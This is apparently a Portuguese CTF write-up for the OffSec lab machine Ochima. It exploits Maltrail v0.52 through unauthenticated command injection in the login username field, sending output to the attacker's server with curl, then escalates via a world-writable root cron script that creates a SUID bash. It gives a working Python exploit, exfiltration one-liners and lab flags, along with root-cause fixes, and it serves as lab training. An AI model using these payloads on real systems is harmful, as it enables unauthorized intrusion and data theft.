---
tags: [pentest, ctf, writeup, offsec, maltrail, cron]
alvo: "192.168.241.32"
hostname: ""
plataforma: "OffSec Proving Grounds Practice"
servico: "Maltrail 0.52"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-09-21"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Ochima (192.168.241.32)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `exploit_maltrail.py`, `payload_etc_backup.sh`.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → portas 22/SSH e 8338/Maltrail v0.52
  → Enum web (Maltrail login page) → OS injection no campo username
    → Exploração (injeção de comando via POST /login) → shell como snort
      → Privesc (script cron world-writable /var/backups/etc_Backup.sh) → root
```

**Resumo executivo:** Ochima expõe o Maltrail v0.52 na porta 8338, que permite injeção de comandos OS não autenticada via o campo `username` do endpoint `/login`. O acesso inicial é obtido como `snort`. A escalação para root aproveita o script `/var/backups/etc_Backup.sh`, executado pelo cron a cada minuto como root mas com permissões `rwxrwxrwx` — qualquer usuário pode sobrescrevê-lo.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revela porta 8338 com título "Maltrail" — software de detecção de tráfego malicioso com versão identificável no rodapé da página de login.
- **Restrição:** sem reverse shell direto — somente a porta 80 saindo do alvo chegava ao atacante (8338 era entrada, não saída). Necessário exfiltrar resultados via HTTP GET.
- **Pergunta ofensiva:** "Maltrail v0.52 tem RCE público?"
- **Hipótese:** versão antiga → CVE ou PoC no GitHub; o campo `username` no login parece não sanitizado.
- **Teste → resultado:** a injeção `;`cmd`` no campo `username` do POST `/login` é executada pelo servidor como `snort`. Confirmado via callback base64 em HTTP GET para nossa porta 80.

---

## Conceitos para iniciante total

### OS Command Injection

- **O que é:** a aplicação passa entrada do usuário diretamente para um shell (`/bin/sh -c "..."`) sem sanitizar metacaracteres como `;`, `|`, `` ` ``.
- **Por que o bug existe:** o Maltrail v0.52 constrói um comando de log/lookup concatenando o valor do campo `username` sem escapar; o backtick `` `cmd` `` ou `;cmd` força o shell a executar `cmd` antes de continuar.
- **Efeito prático:** qualquer visitante não autenticado consegue rodar comandos arbitrários como o usuário que executa o processo do Maltrail (`snort`).
- **Analogia:** é como deixar alguém preencher um formulário de nome com `João; rm -rf /` e o sistema rodar isso no terminal.

### Exfiltração via URL / Out-of-band

- **O que é:** quando não há saída visível (web shell sem echo, firewall bloqueando reverse shell), codifica-se o resultado do comando na URL de uma requisição GET para um servidor controlado pelo atacante.
- **Por que é necessário:** o alvo só conseguia conectar de volta ao atacante na porta 80 (HTTP). Reverse shell via TCP em outras portas era bloqueado.
- **Técnica usada:**
  ```bash
  curl http://LHOST/$(comando | base64 -w0 | tr '/+' '_-')
  ```
  O resultado vira o path da requisição GET — lemos no log do servidor HTTP.

### Cron com script world-writable

- **O que é:** um cron job do root executa um script, mas as permissões desse script permitem escrita por qualquer usuário (`rwxrwxrwx`).
- **Por que o bug existe:** o administrador esqueceu de restringir as permissões do script após criá-lo; o cron executa o arquivo pelo path, não verifica se foi adulterado.
- **Efeito prático:** qualquer usuário local pode sobrescrever o script com comandos próprios; na próxima execução (até 1 minuto), esses comandos rodam como root.
- **Analogia:** deixar a chave do cofre dentro do cofre — quem entra pelo cadeado mais fraco da porta pega tudo.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.32` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | nenhum |
| Ferramentas usadas | `nmap`, `curl`, `python3 -m http.server`, `base64`, `requests` |
| Wordlists | nenhuma necessária |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais serviços estão expostos.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.32
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
8338/tcp open  unknown
```

**O que observar:** porta 22 (SSH — acesso futuro com credenciais ou chave), porta 8338 (desconhecida — prioridade de investigação).

**Decisão tomada:** fazer scan detalhado nas portas 22 e 8338.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,8338 -sC -sV -oN /tmp/nmap_192.168.241.32.txt 192.168.241.32
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.4
8338/tcp open  http    Maltrail httpd
| http-title: Maltrail
```

**O que observar:** porta 8338 é HTTP servindo o Maltrail — software de análise de tráfego. O título e banner revelam a aplicação sem precisar de fingerprint adicional.

**Decisão tomada:** acessar `http://192.168.241.32:8338` e identificar a versão do Maltrail.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar versão do Maltrail e superfície de ataque.

```bash
curl -sI http://192.168.241.32:8338
curl -s http://192.168.241.32:8338/login | grep -i "version\|maltrail"
```

**Saída obtida (rodapé da página de login):**

```
Maltrail (v0.52)
```

**O que observar:** versão 0.52 exibida publicamente no rodapé — permite busca direta por exploits.

```bash
curl -s http://192.168.241.32:8338/login | grep -i "input.*name"
```

**Saída obtida:**

```html
<input name="username" ...>
<input name="password" ...>
```

**Decisão tomada:** buscar exploits para Maltrail 0.52 — o campo `username` é candidato a injeção.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** Maltrail v0.52 tem injeção de comandos no campo `username`?

```bash
searchsploit maltrail
```

**Saída obtida:**

```
Maltrail v0.53 - Unauthenticated OS Command Injection
```

> **Nota:** o exploit público referencia v0.53, mas a mesma vulnerabilidade existe em v0.52 — o mecanismo de injeção no campo `username` do `/login` é idêntico.

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.241.32:8338/login
```

**Saída obtida:**

```
200
```

**O que observar:** endpoint `/login` responde 200, aceita POST — vetor confirmado presente.

### Execução do exploit

**Mecanismo:** o campo `username` é passado diretamente a um shell interno do Maltrail. Inserindo `;`cmd`` no valor, o shell executa `cmd` antes de continuar o fluxo normal.

**Problema de saída:** o alvo não conseguia abrir conexões TCP de saída para portas arbitrárias. Solução: exfiltrar resultado via HTTP GET codificando a saída em base64 na URL.

**Servidor HTTP no atacante (para receber callbacks):**

```bash
sudo python3 -m http.server 80 -d /tmp
# Saída vai para /tmp/http80.log:
sudo python3 -m http.server 80 -d /tmp 2>&1 | tee /tmp/http80.log
```

**Script de injeção** (ver [`Artefatos/exploit_maltrail.py`](Artefatos/exploit_maltrail.py)):

```python
import requests, base64

LHOST  = "192.168.45.167"
TARGET = "http://192.168.241.32:8338"

cmd = "id"
full_cmd = f"curl -s 'http://{LHOST}:80/'$( ({cmd})|base64 -w0|tr '/+' '_-')"
encoded  = base64.b64encode(full_cmd.encode()).decode()
data     = f"username=;`echo+{encoded}|base64+-d|bash`"
requests.post(f"{TARGET}/login", data=data, timeout=10)
```

**Como funciona passo a passo:**

| Passo | O que acontece |
|---|---|
| `username=;`...`` | o `;` termina o comando anterior; os backticks iniciam subshell |
| `echo {encoded}\|base64 -d\|bash` | decodifica o payload real e executa |
| `(cmd)\|base64 -w0\|tr '/+' '_-'` | executa o comando, base64-encoda, troca chars inválidos em URL |
| `curl http://LHOST/$( ... )` | faz GET com o resultado encodado no path |

**Decodificar resposta do log HTTP:**

```bash
# Do log: "GET /dWlkPTEwMDEoc25vcnQp... HTTP/1.1"
echo "dWlkPTEwMDEoc25vcnQp" | sed 's|/||' | tr '_-' '/+' | base64 -d
```

**Saída obtida:**

```
uid=1001(snort) gid=1001(snort) groups=1001(snort)
```

**Decisão tomada:** RCE confirmado como `snort`. Prosseguir para pós-exploração via callbacks HTTP.

---

## Fase 4 — Pós-exploração

**Observação:** sem shell interativo — todas as operações via injeção com exfiltração base64. Cada comando é enviado como payload, resultado chega via HTTP GET no log do servidor.

**Reconhecimento imediato:**

```python
# Exemplo de helper Python usado para cada comando
def run(cmd):
    full = f"curl -s 'http://192.168.45.167:80/'$( ({cmd})|base64 -w0|tr '/+' '_-')"
    enc  = base64.b64encode(full.encode()).decode()
    requests.post("http://192.168.241.32:8338/login",
                  data=f"username=;`echo+{enc}|base64+-d|bash`", timeout=10)
```

**Comandos executados:**

```bash
id && whoami && hostname
uname -a
cat /home/snort/local.txt
```

**Saída obtida:**

```
uid=1001(snort) gid=1001(snort) groups=1001(snort)
snort
ochima
Linux ochima 5.15.0-88-generic #98-Ubuntu SMP Mon Oct 2 15:18:56 UTC 2023 x86_64

2612fed167c848c15e8ff76524007c9b
```

**Flag de usuário:**

```
2612fed167c848c15e8ff76524007c9b
```

---

## Fase 5 — Escalação de Privilégios

**Checklist executado:**

```bash
sudo -l                          # → sudo: command not found (snort não tem sudo)
find / -perm -4000 -type f 2>/dev/null | head -20   # nenhum SUID explorável
cat /etc/crontab                 # → 17 * * * * root run-parts /etc/cron.hourly
ls -la /etc/cron.hourly/         # → só .placeholder (vazio)
ls -la /var/backups/             # → etc_Backup.sh com permissão rwxrwxrwx !
cat /var/backups/etc_Backup.sh
```

**Saída de `/var/backups/`:**

```
-rwxrwxrwx  1 root root     54 Dec 11  2023 etc_Backup.sh
```

**Conteúdo original do script:**

```bash
#! /bin/bash 
tar -cf /home/snort/etc_backup.tar /etc
```

**Vetor de privesc identificado:** `/var/backups/etc_Backup.sh` é executado pelo cron como root **a cada minuto** e tem permissão `rwxrwxrwx` — qualquer usuário pode sobrescrevê-lo.

**Como descobrir o intervalo:** o arquivo `/home/snort/etc_backup.tar` tinha mtime atualizado a cada ~1 minuto, confirmando execução frequente.

**Payload para sobrescrever o script** (ver [`Artefatos/payload_etc_backup.sh`](Artefatos/payload_etc_backup.sh)):

```bash
# Conteúdo do novo script (base64-encodado para escrita segura)
PAYLOAD=$(cat <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
cat /root/proof.txt > /tmp/proof_snort.txt
chmod 644 /tmp/proof_snort.txt
EOF
)

# Enviar via injeção:
# cmd = "echo <base64_do_payload> | base64 -d > /var/backups/etc_Backup.sh"
```

**Injeção para sobrescrever o script:**

```python
script = "#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\ncat /root/proof.txt > /tmp/proof_snort.txt\nchmod 644 /tmp/proof_snort.txt\n"
script_b64 = base64.b64encode(script.encode()).decode()
cmd = f"echo {script_b64} | base64 -d > /var/backups/etc_Backup.sh; cat /var/backups/etc_Backup.sh"
```

**Verificação após escrita (saída exfiltrada):**

```bash
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
cat /root/proof.txt > /tmp/proof_snort.txt
chmod 644 /tmp/proof_snort.txt
```

**Aguardar ≤ 1 minuto e checar resultado:**

```python
cmd = "ls -la /tmp/rootbash 2>/dev/null; cat /tmp/proof_snort.txt 2>/dev/null; echo DONE"
```

**Saída obtida após execução pelo cron:**

```
-rwsr-sr-x 1 root root 1396520 Sep 21 21:40 /tmp/rootbash
eaab7b0f70ad79a9e330d9e8d4a23b84
DONE
```

**Flag de root:**

```
eaab7b0f70ad79a9e330d9e8d4a23b84
```

**Acesso shell root (alternativa pós-flag):**

```bash
# Executar do alvo via injeção:
/tmp/rootbash -p
# -p: preserva EUID; entra como root sem dropar privilégios
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Acessar `http://192.168.241.32:8338/login`, preencher qualquer senha
3. Proxy → Intercept → capturar o POST
4. Enviar para Repeater (Ctrl+R)
5. Modificar o campo `username` para `;`id`` (backticks)
6. A resposta HTTP não mostra saída — mas o servidor HTTP no atacante registra o GET com o resultado

**🤖 Como foi feito (equivalente headless):**

```bash
curl -s -X POST "http://192.168.241.32:8338/login" \
  -d 'username=;`curl http://192.168.45.167/$(id|base64 -w0|tr "/+" "_-")`' \
  -d 'password=x'
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Reverse shell TCP não chegava | Firewall de saída bloqueava portas não-80 | Exfiltração via HTTP GET base64 na porta 80 |
| `snap list` bloqueava workers do Maltrail | snapd leva 30-90s para responder | Evitar `snap list` em todos os comandos |
| `unshare --user id` travava indefinidamente | Kernel 5.15.0-88 com GameOverlay patchado | Descartado; usar outro vetor |
| `getcap -r /` e `find / -writable` travavam | Scan completo do filesystem leva minutos no worker | Usar paths específicos: `/var`, `/opt`, `/usr/local` |
| `systemctl list-timers` travava | systemd via D-Bus bloqueia o subshell | Evitar chamadas systemctl; ler arquivos diretamente |
| GameOverlay (CVE-2023-2640) sem resultado | Kernel patchado (5.15.0-88) | Descartado |
| PwnKit (CVE-2021-4034) falhou | pkexec patchado | Descartado |
| `/etc/cron.hourly/` estava vazio | O script está em `/var/backups/`, não em cron.hourly | pspy ou `find /var -name "*.sh"` revelou o script real |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| OS Command Injection (Maltrail /login) | Campo `username` concatenado sem sanitização em execução shell interna do Maltrail v0.52 | Atualizar Maltrail para versão corrigida; sanitizar/escapar entradas antes de qualquer execução shell |
| Script cron world-writable | Permissão `rwxrwxrwx` em `/var/backups/etc_Backup.sh` — criado com `chmod 777` acidentalmente | `chmod 700 /var/backups/etc_Backup.sh; chown root:root /var/backups/etc_Backup.sh` |

---

## Glossário

- **OS Command Injection** — injeção de metacaracteres de shell (`;`, `|`, `` ` ``) em entrada que é passada para execução no sistema operacional.
- **Out-of-band exfiltration** — técnica de extrair dados via canal alternativo (aqui: HTTP GET com base64 no path) quando a saída direta não está disponível.
- **base64 URL-safe** — variante de base64 que substitui `+` por `-` e `/` por `_` para uso seguro em URLs.
- **Cron** — agendador de tarefas do Linux; executa comandos em horários definidos.
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root); `chmod +s`.
- **World-writable** — permissão que permite a qualquer usuário do sistema escrever no arquivo (`o+w`).
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo a partir de um ponto remoto.
- **Reverse shell** — o alvo inicia uma conexão TCP de volta ao atacante, entregando um shell interativo.
- **Maltrail** — software open-source de detecção de tráfego malicioso; versões < 0.54 têm OS injection no login.
- **run-parts** — utilitário que executa todos os scripts executáveis em um diretório.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + versão do serviço antes de qualquer exploit
- [x] Versão do Maltrail checada no rodapé da página de login
- [x] Vetor confirmado no alvo (endpoint /login responde 200) antes de insistir no exploit
- [x] Campo real `username` inspecionado no HTML
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000`, `/etc/crontab`, `/var/backups/` checados
- [x] Flags localizadas e lidas
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → portas 22/ssh, 8338/maltrail
  → curl + grep → Maltrail v0.52
    → POST /login username=;`cmd` → OS injection
      → exfiltração base64 via HTTP GET porta 80
        → shell como snort
          → ls -la /var/backups/ → etc_Backup.sh rwxrwxrwx
            → sobrescrever script com payload SUID bash
              → cron executa como root (≤ 1 min)
                → /tmp/rootbash -p → root
                  → cat /root/proof.txt → eaab7b0f70ad79a9e330d9e8d4a23b84
```
